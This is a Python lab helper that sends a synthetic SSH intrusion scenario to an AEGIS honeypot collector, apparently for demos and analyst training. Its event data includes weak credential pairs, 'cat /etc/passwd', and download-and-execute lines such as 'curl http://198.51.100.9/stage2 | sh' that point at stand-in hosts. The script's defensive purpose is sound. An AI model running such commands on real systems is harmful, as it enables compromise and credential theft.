#!/usr/bin/env python3
"""Load a synthetic demo scenario into a *lab* AEGIS collector (roadmap AN-06).

Reduces the time to the first investigation: a fresh honeypot console is empty
until an attack arrives, so a new operator has nothing to explore. This sends a
coherent, schema-valid synthetic SSH intrusion scenario (brute force -> valid
credential -> command execution -> staging download) through the real ingest
API, so the dashboard, feed, map, relations graph, IOC workspace and the
case -> redacted-report flow all have realistic data immediately.

Provenance is deliberately unmistakable and lab-safe: every source IP is in the
RFC 5737 documentation range (203.0.113.0/24 / 198.51.100.0/24), every URL/host
is an RFC 2606 ``.example`` / ``.invalid`` name, and credentials are lab-only
strings. Nothing here is real telemetry or a real indicator.

This is a lab helper, never wired into startup. It refuses to do anything until
you point it at a collector you control and supply its sensor key.

Usage:
    AEGIS_SENSOR_API_KEY=... python scripts/load_demo.py            # http://127.0.0.1:8600
    AEGIS_URL=http://host:8600/api/v1/events AEGIS_SENSOR_API_KEY=... \
        python scripts/load_demo.py --simulation   # tag data_mode=simulation

``--simulation`` marks every event ``derived.data_mode = "simulation"`` so a
collector that also holds real telemetry keeps the demo separable (the console
dashboard then shows it only when simulation data is included). Omit it on a
dedicated lab box to have the scenario appear in the default views.
"""

from __future__ import annotations

import argparse
import json
import os
import secrets
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))

from aegis_nexus.security import sign_payload  # noqa: E402

SENSOR_ID = "ssh-decoy-01"
SESSION = "demo-sess-7f3a"  # one correlated session across the scenario
PORT = 2222


def demo_events() -> list[dict]:
    """A coherent synthetic SSH intrusion, oldest first. No timestamps/data_mode.

    All values are lab-safe: RFC 5737 source IP and RFC 2606 names only.
    """
    src = "203.0.113.66"

    def ev(event_type, severity, observed_extra):
        observed = {
            "source_ip": src, "service": "ssh", "protocol": "tcp",
            "destination_port": PORT, "sensor_session_id": SESSION,
        }
        observed.update(observed_extra)
        return {"honeypot": SENSOR_ID, "event_type": event_type,
                "severity": severity, "observed": observed}

    scenario: list[dict] = []
    # 1) Credential brute force: several rejected username/password pairs.
    for user, pw in [("root", "123456"), ("root", "password"), ("admin", "admin"),
                     ("root", "toor"), ("oracle", "oracle")]:
        scenario.append(ev("credential", "medium",
                           {"credential": {"username": user, "password": pw}}))
    # 2) A credential that the decoy "accepts".
    scenario.append(ev("credential", "high",
                       {"credential": {"username": "root", "password": "Summer2026!"}}))
    # 3) Hands-on-keyboard reconnaissance.
    for cmd in ["whoami", "uname -a", "cat /etc/passwd", "ps aux", "crontab -l"]:
        scenario.append(ev("command", "medium", {"command": cmd}))
    # 4) Staging download — yields derived URL/IP indicators via the collector.
    scenario.append(ev("command", "high",
                       {"command": "wget http://staging.example/payload.sh -O /tmp/p.sh"}))
    scenario.append(ev("command", "high",
                       {"command": "curl http://198.51.100.9/stage2 | sh"}))
    # 5) An HTTP decoy probe from the same actor, for cross-service correlation.
    scenario.append({
        "honeypot": "http-decoy-01", "event_type": "request", "severity": "low",
        "observed": {"source_ip": src, "service": "http", "protocol": "tcp",
                     "destination_port": 80, "path": "/.env",
                     "payload": "GET /.env HTTP/1.1"},
    })
    return scenario


def _send(url: str, key: str, simulation: bool) -> int:
    events = demo_events()
    # Spread timestamps across the last ~40 minutes, oldest first.
    base = datetime.now(timezone.utc) - timedelta(minutes=40)
    sent = 0
    for index, event in enumerate(events):
        event["timestamp"] = (base + timedelta(minutes=3 * index)).isoformat()
        if simulation:
            event.setdefault("derived", {})["data_mode"] = "simulation"
        body = json.dumps(event, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
        signed_at = str(int(time.time()))
        nonce = secrets.token_urlsafe(18)
        sensor_id = event["honeypot"]
        headers = {
            "Content-Type": "application/json",
            "X-Aegis-Key": key,
            "X-Aegis-Sensor": sensor_id,
            "X-Aegis-Timestamp": signed_at,
            "X-Aegis-Nonce": nonce,
            "X-Aegis-Signature": sign_payload(key, signed_at, body, nonce),
        }
        request = urllib.request.Request(url, data=body, headers=headers, method="POST")
        try:
            with urllib.request.urlopen(request, timeout=10) as response:
                response.read()
                sent += 1
        except urllib.error.HTTPError as exc:
            print(f"  ! event {index} rejected: HTTP {exc.code} {exc.read().decode()[:200]}",
                  file=sys.stderr)
    return sent


def main(argv: list[str]) -> int:
    parser = argparse.ArgumentParser(description="Load the AEGIS demo scenario (lab only).")
    parser.add_argument("--simulation", action="store_true",
                        help="tag events derived.data_mode=simulation (keep separable from real telemetry)")
    parser.add_argument("--url", default=os.getenv("AEGIS_URL", "http://127.0.0.1:8600/api/v1/events"))
    args = parser.parse_args(argv)

    key = (os.getenv("AEGIS_SENSOR_API_KEY")
           or os.getenv("AEGIS_SSH_SENSOR_API_KEY")
           or os.getenv("AEGIS_INGEST_API_KEY", ""))
    if not key:
        print("Set AEGIS_SENSOR_API_KEY (an allowlisted sensor secret) before loading the demo.",
              file=sys.stderr)
        return 2

    total = len(demo_events())
    print(f"Loading demo scenario ({total} synthetic events, lab-safe) -> {args.url}")
    sent = _send(args.url, key, args.simulation)
    print(f"Ingested {sent}/{total} events.")
    if sent:
        tail = "?include_simulation=true" if args.simulation else ""
        print("Next: open the console, review the Live Feed and Attack Map, pick the "
              "203.0.113.66 session, create a case from an event, link evidence, then "
              "export the shareable (redacted) report.")
        if args.simulation:
            print(f"Simulation data is hidden by default; view it with {tail} on the dashboard.")
    return 0 if sent == total else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
